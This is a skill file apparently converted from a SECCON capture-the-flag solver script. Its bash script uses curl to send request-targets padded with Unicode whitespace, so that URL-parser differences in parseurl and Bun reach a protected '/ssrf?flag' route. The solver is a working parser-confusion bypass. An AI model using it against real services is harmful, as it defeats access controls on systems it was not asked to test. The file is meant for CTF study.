---
id: script-solver-57aee2
name: solver (e54f36)
description: !/usr/bin/env bash curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "/ssrf?flag\u00a0")" curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "http://${SECCON_HOST:-localhost}:3000/ssrf?flag\u2000")" ref: https://github.com/pillarjs/parseurl/blob/1.3.3/index.js#L95-L142 https://github.com/oven-sh/bun/blob/bun-v1.1.36/src/node-fallbacks/url.js#L166-L168
category: web
triggers: [solver, web_exploitation, node.js]
tools: [curl]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-7496f06add32
source_type: script
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solver

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-7496f06add32.json` (`TECH-2127A1F893807EA1`)
**Source validation:** `imported`

## When to use

- solver
- web_exploitation
- Node.js

## Steps

### 1. Review the documented script

!/usr/bin/env bash curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "/ssrf?flag\u00a0")" curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "http://${SECCON_HOST:-localhost}:3000/ssrf?flag\u2000")" ref: https://github.com/pillarjs/parseurl/blob/1.3.3/index.js#L95-L142 https://github.com/oven-sh/bun/blob/bun-v1.1.36/src/node-fallbacks/url.js#L166-L168

**Expected:** The script's inputs and assumptions match the target.

### 2. solver

Run the documented solver script with challenge-specific values.

```bash
#!/usr/bin/env bash

# curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "/ssrf?flag\u00a0")"
curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "/ssrf?flag\ufeff")"
# curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "http://${SECCON_HOST:-localhost}:3000/ssrf?flag\u2000")"

# ref:
# https://github.com/pillarjs/parseurl/blob/1.3.3/index.js#L95-L142
# https://github.com/oven-sh/bun/blob/bun-v1.1.36/src/node-fallbacks/url.js#L166-L168
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`SECCON_HOST`, `L95`, `L142`, `L166`, `L168`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
